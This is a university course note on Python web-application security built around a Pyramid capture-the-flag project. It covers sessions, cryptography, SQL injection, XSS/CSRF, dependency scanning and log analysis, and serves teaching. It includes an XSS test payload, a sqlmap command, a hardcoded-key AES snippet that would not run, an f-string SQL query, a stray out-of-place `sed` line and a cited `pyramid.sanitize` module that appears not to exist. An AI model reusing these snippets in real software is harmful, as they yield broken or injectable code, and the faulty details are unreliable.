---
schema_version: 1
uid: 01M02EX5C9VJP0CQN4ARZN7C0J
titre: Security with Python
type: cours
statut: actif
para: ressource
domaines:
- enseignement
themes:
- informatique
- securite
- python
- developpement-web
- pyramid
- cryptographie
- tests-logiciels
resume: 'Application security course in Python supported by a Pyramid project: authentication, sessions, cryptography, SQL injections, XSS, and CSRF, log analysis, then language-specific vulnerabilities (pickle, eval, subprocess), secret management, and supply chain security.'
niveau: intermediaire
prerequis:
- '[[Python]]'
- '[[Pyramid]]'
auteurs:
- Michaël Launay
langue: en
date_creation: 2023-11-19
date_modification: 2026-12-19
date_verification: 2026-08-28
confidentialite: publique
publication:
- notes-publiques
rag: true
metadata_verifiees: false
uid_source: 01M02EX5C9CQC7J2174DSBY6N6
empreinte_source: 05d244948b5749026106e34add8af669
---
This course aims to provide Master 2 Computer Science students with a thorough understanding of security in the development and use of Python-written software. The course will focus on the fundamental principles of computer security, the application of these principles in Python, and best practices for maintaining security in Python applications.

Before beginning, a brief [Computer Hygiene Guide](https://cyber.gouv.fr/publications/guide-dhygiene-informatique) and [Ten Preventive Golden Rules](https://cyber.gouv.fr/dix-regles-dor-preventives) are recommended, or you may test [Root Me](https://www.root-me.org/).

# I. Course Project and Implementation

We will develop a "Capture the Flag" style application to illustrate and test the course content.
To do this, we will proceed as follows:

## 1. Team Formation

- The class will be divided into teams of three or four students.
- Each team will be pitted against one or two other teams to collaborate and compete.

## 2. Development of a Python/Pyramid Application

The application will be developed in multiple phases using Python with Pyramid, each designed to be successively attacked and defended. Each phase will be run in production mode (without the development toolbar) and, if no results are obtained from attackers, then in "development" mode with the `pyramid_debugtoolbar` module. Each team will publish their source code on a Git repository under the GPL license. The application will allow visitors to become members (by entering their email address and password), and then allow logged-in members to change the background image and/or leave comments that will be added to existing ones and displayed as the main content. Adding a comment or changing the background image will trigger an email to other members, including the administrator. To accelerate development, we will use Copilot and/or ChatGPT.
The design documentation must follow [[Architecture des logiciels#18. Documentation: ISO 42010, C4, UML, ADR, and arc42]]

## 3. Development Phases

Here are the phases we will follow and improve after each chapter of the course:
- **Phase 0:** Web application with no security measures and use of ngrep.
- **Phase 1:** Use of a web server (apache2) and use of SSL certificates (self-signed), if using Ubuntu [[GNULinux#Security]] ufw (see [[GNULinux#iptables and ufw]]) and fail2ban (see [[GNULinux#fail2ban]]).
- **Phase 2:** Implementation of access and operation logging, recording network packets with tcpdump and viewing with Wireshark.
- **Phase 3:** Client-side input validation (using browser developer tools) and XSS.
- **Phase 4:** Server-side input validation.
- **Phase 5:** Use of simple cookies.
- **Phase 6:** Implementation of signed cookies.
- **Phase 7:** User session management.
- **Phase 8:** Storing passwords in plaintext.
- **Phase 9:** Storing passwords in an encrypted manner.

## 4. Application Features

- **Background Image Display and Modification:** The application will display a default background image. Members, once logged in, will be able to modify this image via a dedicated form.
- **User Registration:** Visitors will be able to register for the application by filling out a registration form, providing their email address and creating a password.
- **User Account Management:** After registration, users will be able to log in, update their profile, and manage their account settings.
- **Community Interaction and Engagement:** Members will be able to leave comments on the background image, creating interaction and community engagement.

## 5. Image Submission and Moderation

- **User Image Submissions:** Members will be able to submit new background images for the application's homepage.
- **Administrator Notification:** When a new image is submitted, the application will automatically send an email to the administrator to inform them that an image is awaiting moderation.
- **Moderation Process:** The administrator will log into the application to review submitted images. They will have an interface allowing them to view, accept, or reject submissions.
- **Decision Notification:** Once a decision is made, the application will send an email to the user who submitted the image, informing them of the acceptance or rejection of their image.
- **Background Image Update:** If an image is accepted, it will be automatically updated as the new background image for the application.

### 6. Additional Features

- **Voting and comments.** Members can vote on submitted images and leave comments to interact with the community.
- **Administrator Dashboard:** A dashboard will be available for the administrator, allowing them to easily manage submissions, user accounts, and view application statistics.
- **Security and Privacy:** Robust security measures will be implemented to protect user data and prevent abuse, particularly through session management, input validation, and secure authentication.

# II. Introduction to Python Security

## 1. Overview of Computer Security

### Fundamental Concepts

Computer security encompasses a set of strategies to protect computer systems, networks, and data from unauthorized access or harmful modifications. It includes various aspects such as confidentiality, integrity, availability, and authenticity. Key concepts include:

- **Confidentiality:** Ensuring information is accessible only to authorized individuals.
- **Integrity:** Guaranteeing that data is not altered without authorization.
- **Availability:** Ensuring information and resources are available to authorized users when needed.
- **Authentication and Authorization:** Verifying user identities and controlling their access to resources.
- **Cryptography:** Using mathematical techniques to secure data.

### Importance of Security in Software Development

Security is crucial in software development for several reasons:

- **Data Protection:** Applications often handle sensitive data that must be protected.
- **Regulatory Compliance:** Many industries are subject to strict data security standards.
- **User Trust:** Security strengthens user trust in the application and organization.
- **Attack Prevention:** Strong security reduces the risk of cyberattacks and data breaches.

## 2. Introduction to Python

### Brief History and Popularity

Python, created by Guido van Rossum and first released in 1991, is a high-level, interpreted, and versatile programming language. It has gained popularity due to its clear and readable syntax, extensive standard library, and use across various domains such as web development, data analysis, artificial intelligence, and scripting.
See [[Python]]

### Security Features and Vulnerabilities

Python, like any programming language, has security features as well as potential vulnerabilities:

- **Memory Management:** Python uses automatic memory management, which reduces the risk of memory-related bugs, such as buffer overflows.
- **Libraries and Frameworks:** Python offers robust libraries for security, such as `cryptography`, `hashlib`, and `ssl`.
- **Common Vulnerabilities:** Despite its strengths, Python is not immune to vulnerabilities such as SQL injection, XSS (Cross-Site Scripting) attacks, and insecure configuration.
- **Importance of Secure Code:** It is crucial for Python developers to follow secure coding best practices to minimize vulnerability risks.

# II. Security Principles in Python Programming

## 1. Authentication and Access Management

Authentication and access management are critical components of security in programming. In Python, these aspects are managed through various mechanisms and practices.

### Authentication Mechanisms

Authentication is the process of verifying a user's identity. In Python, several methods can be used to implement authentication:

- **Basic Authentication:** This is the simplest method, where users provide a username and password. Python can integrate this form of authentication using libraries like `Flask-Login` for web applications.
    
- **Token-Based Authentication:** This method uses tokens, often in the form of JWT (JSON Web Tokens), to authenticate users. Libraries such as `PyJWT` facilitate this approach in Python.
    
- **OAuth and OpenID Connect:** For applications requiring third-party authentication (such as Google or Facebook), Python supports protocols like OAuth 2.0 and OpenID Connect using libraries like `Authlib`.
    
- **Multi-Factor Authentication (MFA):** Adding additional security layers, such as sending codes via SMS or using authentication apps, can be integrated into Python to enhance security.
### Role and Permission Management

Role and permission management involves controlling access to different parts of an application based on the user's role. Python allows for efficient management of these aspects:

- **Role-Based Access Control (RBAC):** This approach assigns permissions to specific roles (such as administrator, regular user), and users are assigned these roles. Python frameworks like Django offer built-in features for RBAC.
    
- **Attribute-Based Access Control (ABAC):** More flexible than RBAC, ABAC allows defining access policies based on user attributes, resource attributes, and environmental factors. While more complex to implement, it can be customized in Python according to the application's needs.
    
- **Fine-Grained Permission Management:** For more granular control, Python allows defining specific permissions for particular actions or resources within the application, using frameworks like Flask or Django.
    
- **Audit and Logging:** It is crucial to maintain logs of authentication activities and permission changes for security audits. Python, with libraries like `logging`, enables effective logging of these events.
## 2. Session Management

Session management is a vital aspect of security in web applications. Using the Python Pyramid framework, we can implement sessions securely and protect against common attacks.
### Secure Session Creation and Management with Pyramid

#### Session Creation

Pyramid offers several methods for managing sessions. A common approach involves using session cookies, where a unique session identifier is stored in a client-side cookie, while session data is stored on the server.

- **Using `pyramid.session`:** Pyramid provides the `pyramid.session` module, which offers interfaces for session management. You can use `SignedCookieSessionFactory` or `UnencryptedCookieSessionFactory` to create session factories.
    
- **Secure Session Storage:** It is crucial to store session data securely. Pyramid allows the use of databases or in-memory storage systems to securely store session data.
    
- **Session Expiration:** Sessions should have a limited lifespan to reduce the risk of hijacking. Pyramid enables configuring session expiration to ensure they do not remain active indefinitely. 

#### Session Management

Effective session management involves securely tracking and updating sessions.

- **Session ID Renewal:** After a successful authentication, it is recommended to renew the session ID to prevent session fixation attacks. Pyramid provides ways to regenerate the session ID.
    
- **Session Validation:** Sessions must be validated on each request to ensure they remain active and legitimate. Pyramid allows implementing custom validation mechanisms.   

### Session Attack Protection Mechanisms

#### Protection Against Session Fixation

Session fixation occurs when an attacker forces a session identifier onto a user. To counter this, Pyramid allows regenerating session identifiers after each authentication.

#### Session Cookie Security

Session cookies can be vulnerable to interception or manipulation.

- **Use of HTTPS:** Pyramid can be configured to ensure session cookies are transmitted only via HTTPS, preventing their interception over unsecured connections.
    
- **Secure Cookie Attributes:** Set attributes such as `HttpOnly` and `Secure` on session cookies to prevent client-side access and ensure secure transmission.
#### Detection and Handling of Abnormal Sessions

Pyramid enables setting up mechanisms to detect abnormal session behavior, such as inconsistent geographic locations or unusual access patterns, allowing for quick responses to suspicious activities.

### 3. Cryptography

Cryptography plays a crucial role in securing data and communications in Python applications. By using cryptography libraries with the Pyramid framework, you can effectively implement encryption, hashing, and digital signatures.

#### Using Python Cryptography Libraries

##### Library Selection
- **`cryptography`:** The reference library today. It exposes a *recipes* layer deliberately difficult to misuse — `Fernet` for authenticated symmetric encryption — and low-level primitives for cases that require them. This is the default choice.
- **PyCryptodome:** A maintained fork of the old *PyCrypto* library, still useful for algorithms not exposed by `cryptography`.

> **Never install `pycrypto`.** The original package has been abandoned since 2013 and contains unpatched vulnerabilities, including a buffer overflow (CVE-2013-7459). The name is nearly identical: `pycryptodome` is the living package, `pycrypto` the dead one. This is exactly the kind of confusion that typosquatting exploits, as described later.

These libraries are compatible with Pyramid and can be integrated into Pyramid applications to enhance security.

#### Practical Examples

##### Encryption
Encryption is used to transform data into an unreadable format without the appropriate key.

- **Example with PyCryptodome:**
  ```python
  from Cryptodome.Cipher import AES
  key = b'Clé secrète de 16 bytes'
  cipher = AES.new(key, AES.MODE_EAX)
  ciphertext, tag = cipher.encrypt_and_digest(data)
  ```

  In this example, we use AES for symmetric encryption. `data` represents the data to be encrypted.

##### Hashing
Hashing is used to create a unique fingerprint of a set of data.

- **Example with Cryptography:**
  ```python
  from cryptography.hazmat.primitives import hashes
  digest = hashes.Hash(hashes.SHA256())
  digest.update(b'données à hacher')
  hash = digest.finalize()
  ```

  Here, SHA256 is used to generate a digital fingerprint of the data.
##### Digital Signatures
Digital signatures are used to verify the authenticity and integrity of data.

- **Example with Cryptography:**
  ```python
  from cryptography.hazmat.primitives import serialization, hashes
  from cryptography.hazmat.primitives.asymmetric import padding, rsa

  private_key = rsa.generate_private_key(
      public_exponent=65537,
      key_size=2048,
  )

  message = b'Message à signer'
  signature = private_key.sign(
      message,
      padding.PSS(mgf=padding.MGF1(hashes.SHA256()), salt_length=padding.PSS.MAX_LENGTH),
      hashes.SHA256()
  )
  ```

  In this example, we use RSA to generate a digital signature for the message.

#### Integration with Pyramid

To integrate these cryptography functions into a Pyramid application, first install the library (preferably `cryptography`, or `pycryptodome` if a specific algorithm is required) via pip. Then, import and use them in the Pyramid application code, whether to secure stored data, encrypt client-server communications, or for other security needs.

# III. Common Vulnerabilities and Attacks in Python

## 1. SQL Injection

SQL injection is a common security vulnerability in web applications that allows attackers to inject malicious SQL commands into insecure inputs, thereby compromising the database. In web applications, it is crucial to understand and prevent these attacks.

### Understanding SQL Injection

SQL injection occurs when an attacker uses user inputs (such as web forms) to send unauthorized SQL commands to a database. This can lead to undesired actions, such as reading, modifying, or deleting sensitive data.

### Prevention of SQL Injection

#### Using Parameterized Queries
The most effective method to prevent SQL injection is to use parameterized queries, where user inputs are treated as parameters rather than part of the SQL query.

- **Example with SQLAlchemy (a commonly used ORM with Pyramid):**
  ```python
  from sqlalchemy.orm import sessionmaker
  from myapp.models import MaTable

  Session = sessionmaker(bind=some_engine)
  session = Session()

  # Utilisation de requêtes paramétrées
  param = request.params.get('user_input')
  result = session.query(MaTable).filter(MaTable.colonne == param).all()
  ```

  In this example, `param` represents the user input. Instead of concatenating `param` directly into the SQL query, it is passed as a parameter to the `filter` method. This prevents the execution of any malicious SQL code that might be included in `param`.

#### Escaping Inputs
Although parameterized queries are preferred, escaping user inputs is another prevention method. This involves ensuring that inputs are cleaned of any elements that could be interpreted as SQL code.

- **Example with manual escaping:**
  ```python
  def escape_sql_input(input):
      # Fonction pour échapper les caractères spéciaux
      return input.replace("'", "''")

  escaped_input = escape_sql_input(request.params.get('user_input'))
  query = f"SELECT * FROM MaTable WHERE colonne = '{escaped_input}'"
  ```

  Here, `escape_sql_input` is a simple function to escape special characters. However, it is generally recommended to use escaping methods provided by libraries rather than implementing your own.

#### Input Validation
Another strategy is to validate user inputs to ensure they match an expected format, such as numbers or email addresses, before processing them.

### Integration with Pyramid
In a Pyramid application, these prevention practices should be integrated at every point where user inputs are received and processed. By using SQLAlchemy to manage database interactions and applying rigorous input validation and cleaning, the risk of SQL injection can be significantly reduced.

## 2. Cross-Site Scripting (XSS) and Cross-Site Request Forgery (CSRF)
Cross-Site Scripting (XSS) and Cross-Site Request Forgery (CSRF) are two common types of attacks in web applications. Understanding these attacks and knowing how to prevent them is essential for the security of Python applications using Pyramid.

### Cross-Site Scripting (XSS)

#### Explanation
XSS occurs when an attacker injects malicious JavaScript code into a web page, typically through unsecured user inputs. This malicious script can then be executed in the end user's browser, leading to session theft, phishing attacks, and more.

#### Example
Suppose a Pyramid application allows users to submit comments but does not properly filter inputs. An attacker could submit a comment containing malicious JavaScript code, such as `<script>alert('XSS');</script>`, which would then execute in the browser of any user viewing that comment.

#### Prevention
- **Escaping Special Characters:** Use escaping functions to clean user inputs of any potentially executable code.
- **Using Secure Templates:** Pyramid uses template engines like Chameleon, which automatically escape inputs to prevent XSS.
- **Content Security Policies (CSP):** Implement CSPs to limit the resources that can be loaded and executed on web pages.

### Cross-Site Request Forgery (CSRF)

#### Explanation
CSRF occurs when an attacker tricks an authenticated user into submitting an unwanted request to a web application. This can result in unauthorized actions being performed with the target user's privileges.

#### Example
In a Pyramid application, if a user is logged in and an attacker can trick them into clicking a link or loading an image, this could trigger a request (such as a money transfer or password change) without the user's knowledge.

#### Prevention
- **Anti-CSRF Tokens:** Pyramid facilitates the use of anti-CSRF tokens. These tokens are embedded in forms and verified on each submission to ensure the request originates from the site itself.
- **Origin Verification:** Verify the `Referer` or `Origin` headers of requests to ensure they come from a legitimate source.

### Integration with Pyramid
To integrate these security measures into a Pyramid application:

- Use Pyramid's built-in templating system for automatic input escaping to prevent XSS.
- Enable and configure Pyramid's CSRF protection for all form submissions.

## 3. Security Vulnerabilities in Dependencies

### III.3. Security Vulnerabilities in Python Dependencies

Dependency management is a crucial aspect of secure Python development. Third-party libraries and frameworks, while facilitating development, can introduce vulnerabilities into applications. Secure management of these dependencies is therefore essential to maintain the integrity and security of Python applications.

#### Secure Management of Third-Party Libraries

##### Audit and Selection of Dependencies
Before integrating a third-party library into your Python project:

- **Evaluate the Source:** Check the reliability of the library's source. Prioritize well-maintained and widely used libraries.
- **Check for Updates and Maintenance:** A regularly updated library is more likely to have addressed known security flaws.
- **Read the Documentation:** The documentation should mention the security practices adopted by the library.

##### Regular Updates
Ensure that all third-party libraries used in your project are regularly updated:

- **Use Package Managers:** Tools like `pip` make it easy to update libraries.
- **Schedule Regular Audits:** Integrate regular audits into your development routine to check and update dependencies.

#### Tools for Detecting and Resolving Vulnerabilities

##### Using Security Analysis Tools

- **Safety:** A command-line tool that scans a Python environment for libraries known to have security vulnerabilities.
  ```bash
  pip install safety
  safety check
  ```
- **PyUp.io:** A service that monitors your project's dependencies and alerts you to known vulnerabilities.
- **Snyk:** An tool that not only detects vulnerabilities in dependencies but also provides fixes.

##### Integration into the Development Process

- **Continuous Integration (CI):** Integrate these tools into your CI pipeline to automate vulnerability monitoring. This can include security checks at every commit or before each deployment.
- **Code Reviews:** Encourage regular code reviews that include an evaluation of the dependencies used.

##### Reacting to Vulnerability Discoveries

- **Action Plan:** Establish a clear action plan for quickly updating or replacing vulnerable dependencies.
- **Active Monitoring:** Stay informed about the latest vulnerabilities by subscribing to security bulletins or specialized RSS feeds.

#### Training and Awareness

- **Developer Education:** Ensure your team is aware of the risks associated with third-party dependencies and knows the best practices for library management.
- **Knowledge Sharing:** Encourage sharing information about security issues and new vulnerabilities within the team.
# IV. Python Security Best Practices

## 1. Secure Coding

Secure coding is a set of practices aimed at reducing vulnerabilities in code and improving application security. In Python, and specifically within the context of developing applications with the Pyramid framework, it is essential to follow certain rules and conventions to ensure secure coding.

### Rules and Conventions for Secure Coding

#### Input Validation and Sanitization
- **Rigorous Validation:** All user inputs must be validated to ensure they conform to an expected format. For example, if an input should be a number, ensure it contains only digits.
- **Sanitization:** Clean inputs to remove any potentially dangerous elements, such as scripts or HTML tags in text fields. Pyramid provides tools for this, such as the `pyramid.sanitize` module.

#### Exception Handling and Logging
- **Error Handling:** Use exception handling to process errors securely without revealing sensitive information to the user. For example, avoid displaying detailed database error messages.
- **Secure Logging:** Ensure logs do not contain sensitive information. Use Python's `logging` module to securely record important activities.

#### Dependency Security
- **Library Management:** Use tools like `pip` to keep your third-party libraries up to date. Ensure you only use libraries from reliable sources.

### Code Analysis and Peer Review

#### Static Analysis Tools
- **Linters and Code Analyzers:** Use tools such as `flake8`, `pylint`, or `bandit` to statically analyze code for security issues and coding style compliance.
- **Example with Bandit:**
  ```bash
  pip install bandit
  bandit -r my_pyramid_project/
  ```
  Bandit will analyze the Pyramid project for common security vulnerabilities.

#### Team Code Review
- **Code Review Practices:** Implement code reviews where peers examine and discuss code changes. This helps identify security issues that static analysis might miss.
- **Integration with Version Control Tools:** Use platforms like GitHub or GitLab, which facilitate code reviews within merge requests (pull requests).

#### Tests and QA
- **Unit and Integration Tests:** Write tests to validate business logic and security use cases. Use testing frameworks like `pytest` to test Pyramid applications.
- **Automated Security Tests:** Integrate security tests into your CI/CD pipeline. Tools like `OWASP ZAP` can be used to perform automated security scans.
## 2. Security Testing

Security testing is an essential step in developing secure applications. It encompasses a variety of techniques and tools designed to discover and address vulnerabilities.

### Introduction to Penetration Testing

#### What is a Penetration Test?
- **Definition:** A penetration test, or pentest, is a security testing method where testers, acting as potential attackers, attempt to exploit vulnerabilities in a system or application.
- **Objective:** The objective is to identify security flaws before they are exploited by real attackers, allowing developers to fix them.

#### Penetration Testing Methodologies
- **Internal vs. External Tests:** Tests can be conducted from inside the network (internal test) or from outside (external test) to simulate different attack perspectives.
- **Automated vs. Manual Tests:** Penetration tests can be automated using specific tools or performed manually by security experts.

### Using Python-Specific Security Testing Tools

#### Vulnerability Scanning Tools
- **OWASP ZAP:** An open-source tool for testing web applications. Although not specific to Python, it is very useful for testing web applications developed with frameworks like Pyramid.
- **Bandit:** A static analysis tool for Python, ideal for detecting common vulnerabilities in Python code.

#### Bandit Usage Example
```bash
pip install bandit
bandit -r /path/to/your/python/project
```
This example shows how to use Bandit to recursively scan a Python project for security vulnerabilities.

#### SQL and XSS Testing
- **SQLMap:** An automated tool for detecting and exploiting SQL injection vulnerabilities in web applications.
- **XSSer:** A framework for detecting, exploiting, and reporting XSS vulnerabilities.

#### Example Usage of SQLMap
```bash
sqlmap -u "http://example.com/page?param=test" --batch
```
This example demonstrates the use of SQLMap to test for SQL injection vulnerabilities in a specific URL of a web application.

#### Python Testing Frameworks
- **Pytest:** A powerful testing framework for Python that can be extended to include security tests.
- **Hypothesis:** A property-based testing framework that automatically generates test cases to uncover unexpected bugs.
## 3. Secure Maintenance and Updates

Secure maintenance and updates are fundamental aspects to ensure the longevity and security of Python applications. These practices involve adopting rigorous update strategies and effectively managing security patches.

### Update Strategies

#### Regular Scheduling
- **Scheduled Updates:** Establishing a regular schedule for updates ensures that the application and its dependencies are always up to date with the latest security fixes.
- **Technology Watch:** Stay informed about the latest updates and security advisories for the technologies you use.

#### Testing Before Production
- **Test Environment:** Test all updates in a development or testing environment before deploying them to production to avoid service disruptions.
- **Automated Testing:** Use continuous integration tools to automate testing of new updates.

#### Progressive Approach
- **Progressive Deployment:** Introduce updates gradually in the production environment to minimize risks. Tools like Docker containers can facilitate this approach.

### Security Patch Management

#### Rapid Monitoring and Application
- **Responsiveness:** Be quick to apply security patches, especially for critical vulnerabilities.
- **Notification Systems:** Use automated notification systems to be alerted as soon as a security patch becomes available.

#### Dependency Management
- **Dependency Management Tools:** Use tools like `pip` for Python, which can alert you when a dependency is outdated or vulnerable.
- **Regular Dependency Audits:** Conduct regular audits of your dependencies to detect potential vulnerabilities.

#### Documentation and Tracking
- **Update Documentation:** Maintain a record of all updates and applied patches to facilitate tracking and auditing.
- **Patch Policy:** Develop a clear policy for patch management, including who is responsible for applying patches, how and when they are applied.

# VII. Log Analysis and Management in Python

This chapter will cover the techniques and tools necessary for traversing and analyzing logs in the context of Python application security. It will focus on extracting relevant information from logs, such as access details, and structuring this information in a meaningful way.

## 1. Introduction to Log Management

Log management is a fundamental aspect of information security. Logs, or event logs, play a crucial role in monitoring, diagnosing, and securing computer systems. In Python, effective log management can significantly contribute to detecting and preventing security incidents.

### Importance of Logs for Security

Logs are essential for security for several reasons:
```bash
sed -i 's/alirpunkto/simple_app/g' {}
```
- **Incident Detection:** Logs allow for the detection of abnormal or suspicious activities that may indicate a compromise attempt or an ongoing attack.
- **Audit and Compliance:** They provide a history of events that can be used for security audits, helping to ensure compliance with regulations and internal policies.
- **Forensic Analysis:** In the event of a security breach, logs are a valuable resource for understanding how the incident occurred and what measures to take to prevent similar incidents in the future.
- **Proactive Problem Prevention:** Regular analysis of logs can help identify vulnerabilities or misconfigurations before they are exploited.

### Types of Logs and Their Role in Cybersecurity

There are several types of logs, each playing a specific role in cybersecurity:

- **Access Logs:** They record attempts to access systems and applications, including both successful and failed login attempts. These logs are crucial for detecting unauthorized access attempts.
- **Transaction Logs:** In web applications, for example, they can record user actions such as financial transactions or data modifications.
- **Error Logs:** They provide information about errors occurring within systems and applications. Analyzing these logs can reveal attempts to exploit vulnerabilities.
- **System Logs:** They record events at the operating system level, including service startups and shutdowns, as well as kernel messages.
- **Application Logs:** Specific to an application, they record events within that application, offering a detailed view of its operation and performance.

Each type of log provides a different but complementary perspective, contributing to an overall view of the system's security. In Python, libraries such as `logging` can be used to implement and manage these different types of logs effectively.

## 2. Log Collection and Storage

Appropriate collection and storage of logs are essential to ensure effective analysis and data security. In Python, various methods and practices can be used to collect and store logs securely.

### Log Collection Methods in Python

#### Using the `logging` Library
- **Basic Configuration:** Python provides an integrated logging library, `logging`, which can be configured to collect logs at different severity levels (DEBUG, INFO, WARNING, ERROR, CRITICAL).
  ```python
  import logging
  logging.basicConfig(level=logging.INFO)
  ```
- **Handlers and Formatters:** Handlers and formatters can be used to direct logs to different destinations (files, consoles, online services) and to format log messages.
  ```python
  handler = logging.FileHandler('app.log')
  formatter = logging.Formatter('%(asctime)s - %(name)s - %(levelname)s - %(message)s')
  handler.setFormatter(formatter)
  logging.getLogger('').addHandler(handler)
  ```

#### Integration with Web Frameworks
- **Pyramid and Flask:** Frameworks like Pyramid and Flask offer integrations with the `logging` library to collect web application-specific logs, such as incoming requests and responses.

#### Centralized Logging
- **Using Centralized Systems:** For distributed applications, consider using tools like ELK (Elasticsearch, Logstash, Kibana) or Graylog to centralize log collection.

### Best Practices for Secure Log Storage

#### Securing Log Files
- **Access Control:** Restrict access to log files to prevent unauthorized modifications or information leaks.
- **Encryption:** Consider encrypting log files, especially when they contain sensitive information.

#### Storage Space Management
- **Log Rotation:** Implement a log rotation policy to prevent log files from becoming too large. Tools like `logrotate` can be used to automate this process.
- **Archiving:** Older logs should be archived to maintain history while freeing up storage space.

#### Compliance and Retention
- **Retention Policies:** Define log retention policies based on legal requirements and business needs.
- **Secure Deletion:** When logs are no longer needed, they should be securely deleted to prevent data recovery.

#### Backup and Recovery
- **Regular Backups:** Ensure that logs are included in the system's regular backups.
- **Recovery Plans:** Prepare recovery plans in case of data loss to ensure business continuity.

## 3. Log Analysis with Python

Log analysis is a critical step to understand application behavior and proactively detect security issues. Python offers several tools and libraries that facilitate log analysis.

### Python Tools and Libraries for Log Analysis

#### Parsing and Analysis Libraries
- **PyParsing:** A library that can be used to build custom parsers for specific log formats.
- **Python-Dateutil:** Useful for analyzing dates and times in logs.
- **Pandas:** Ideal for manipulating and analyzing structured data, including logs, especially for large volumes of data.

#### Tools for Analysis and Visualization
- **Matplotlib and Seaborn:** These visualization libraries can be used to create graphs and visualizations from data extracted from logs.
- **Jupyter Notebooks:** An interactive environment that can be used for exploratory log analysis, combining code, visualization, and documentation.

#### Specialized Log Analysis Tools
- **ELK Stack:** Although not specific to Python, the ELK Stack (Elasticsearch, Logstash, Kibana) is widely used for log analysis. Python can be used to send logs to Logstash or Elasticsearch.

### Information Extraction: Dates, Events, Errors

#### Parsing Dates and Times
- Use `python-dateutil` to analyze dates and times in logs. For example, to convert timestamps into readable formats or calculate durations between events.

#### Extracting Events and Errors
- **Regex:** Use regular expressions (regex) to extract specific information from logs, such as error codes or alert messages.
- **Pandas-Based Analysis:** Load logs into a Pandas DataFrame to filter, sort, and analyze events. For example, identify activity spikes or error trends.

#### Example Analysis with Pandas
```python
import pandas as pd

# Charger les logs dans un DataFrame
df = pd.read_csv('logs.csv', parse_dates=['timestamp'])
df.sort_values('timestamp', inplace=True)

# Analyser les erreurs fréquentes
print(df[df['level'] == 'ERROR']['message'].value_counts())
```

#### Visualizing Log Data
- Use Matplotlib or Seaborn to create graphs illustrating trends in logs, such as errors over time or the distribution of log levels (INFO, ERROR, etc.).

## 4. Filtering and Classifying Access

In log management, filtering and classifying access are essential to isolate relevant information and understand activity patterns within an application or system. In Python, various techniques can be used to filter and categorize logs, particularly based on IP addresses and other criteria.

### Log Filtering Techniques to Extract Specific Information

#### Using Pandas for Filtering
- **Condition-Based Filtering:** With Pandas, you can filter logs based on specific conditions. For example, filter logs to show only those of a certain severity level or containing a specific message type.
  ```python
  import pandas as pd

  logs_df = pd.read_csv('logfile.csv')
  error_logs = logs_df[logs_df['level'] == 'ERROR']
  ```

#### Applying Regular Expressions
- **Pattern Matching:** Regular expressions are a powerful tool for filtering logs by searching for specific patterns. For example, you can use regex to identify IP addresses, user identifiers, or specific error codes in logs.

#### Real-Time Filtering
- **Using Logging Libraries:** Libraries like `logging` in Python allow real-time log filtering based on log level, message, or sender.

### Classification of Accesses by IP Address and Other Criteria

#### IP Address-Based Classification
- **Identifying Trends:** Use the IP address to identify access patterns, such as repeated login attempts from the same IP address, which could indicate a brute force attack.
- **Geolocation:** IP addresses can also be used for geolocation, enabling the detection of suspicious or unusual access based on geographic location.

#### Other Classification Criteria
- **User Behavior-Based Classification:** For example, categorize logs based on user navigation behavior, such as sequences of actions performed.
- **Time-Based Classification:** Identify trends based on time periods, such as peak access hours or periods of unusual activity.

#### Example of Classification with Pandas
```python
# Classification basée sur l'adresse IP
ip_counts = logs_df['ip_address'].value_counts()
suspicious_ips = ip_counts[ip_counts > threshold]

# Classification basée sur le temps
logs_df['timestamp'] = pd.to_datetime(logs_df['timestamp'])
logs_df.set_index('timestamp', inplace=True)
access_during_night = logs_df.between_time('00:00', '04:00')
```

## 5. Protocol and Behavior Analysis

Analyzing protocols and behaviors from logs is an important step to understand how users and systems interact with an application. This analysis can reveal crucial information about security, performance, and general application usage.

### Identification of Used Protocols

#### Protocol Recognition in Logs
- **Protocol Information Extraction:** Use parsing methods to identify the protocol used in requests or transactions. This may include HTTP, HTTPS, FTP, SMTP, etc.
- **Protocol-Based Filtering:** Filter logs to isolate activities based on a specific protocol. For example, isolate all HTTP requests to analyze web traffic.

#### Using Python for Protocol Parsing
- **Regular Expressions:** Use regex to identify and extract protocol-related information from logs.
- **Parsing Libraries:** Use libraries like `pyParsing` for more complex protocol analysis.

### Behavior Pattern Analysis and Anomaly Detection

#### Behavior Analysis
- **Usage Patterns:** Identify normal usage patterns based on logs, such as peak activity hours or typical user action sequences.
- **Detection of Suspicious Activities:** Activities that deviate from established patterns, such as connections at unusual hours or high rates of failed requests, may indicate suspicious behavior.

#### Anomaly Detection with Python
- **Statistical Analysis:** Use statistical methods to detect deviations from established norms. Libraries like `SciPy` or `NumPy` can be helpful for this.
- **Machine Learning:** Machine learning techniques can be applied to identify abnormal behavior. Libraries like `scikit-learn` provide tools to implement anomaly detection models.

#### Example of Behavior Analysis with Pandas
```python
import pandas as pd

logs_df = pd.read_csv('access_logs.csv')
# Supposons que 'action' représente différents types d'activités dans l'application
common_actions = logs_df['action'].value_counts().head(10)
print("Actions les plus courantes:", common_actions)

# Identifier les activités rares
rare_actions = logs_df[~logs_df['action'].isin(common_actions.index)]
print("Actions rares:", rare_actions['action'].value_counts())
```

## 6. Visualization and Reporting

Visualization and report generation are crucial aspects of log analysis, transforming complex raw data into comprehensible and actionable information. In Python, various tools and libraries facilitate the creation of detailed visualizations and reports.

### Creating Dashboards and Reports for Easy Interpretation

#### Dashboard Development
- **Interactive Dashboards:** Use tools like Dash by Plotly or Bokeh to create interactive dashboards. These dashboards can display real-time visualizations of log data, providing a quick and detailed overview of system activities and performance.
- **Integration with Monitoring Tools:** Integrate your visualizations with existing monitoring platforms, such as Grafana, which can combine log data with other monitoring sources.

#### Automated Reports
- **Periodic Reports:** Automate the generation of periodic reports that summarize key activities, trends, and anomalies detected in logs. These reports can be configured to be sent at regular intervals via email or stored in a centralized location.

### Using Python Libraries for Data Visualization

#### Matplotlib and Seaborn
- **Charts and Plots:** Use Matplotlib to create standard charts such as bar charts, histograms, and line plots. Seaborn, which builds on Matplotlib, offers more advanced visualization capabilities and aesthetic themes.
- **Example:**
  ```python
  import matplotlib.pyplot as plt
  import seaborn as sns

  # Supposons que logs_df est un DataFrame Pandas contenant des données de log
  sns.countplot(x='error_type', data=logs_df)
  plt.title('Distribution des Types d\'Erreurs')
  plt.show()
  ```

#### Plotly and Bokeh
- **Interactive Visualizations:** For more interactive visualizations, Plotly and Bokeh are excellent choices. They allow creating interactive charts that can be embedded in web applications or Jupyter notebooks.
- **Example with Plotly:**
  ```python
  import plotly.express as px

  fig = px.line(logs_df, x='timestamp', y='response_time')
  fig.show()
  ```

#### Integration with Jupyter Notebooks
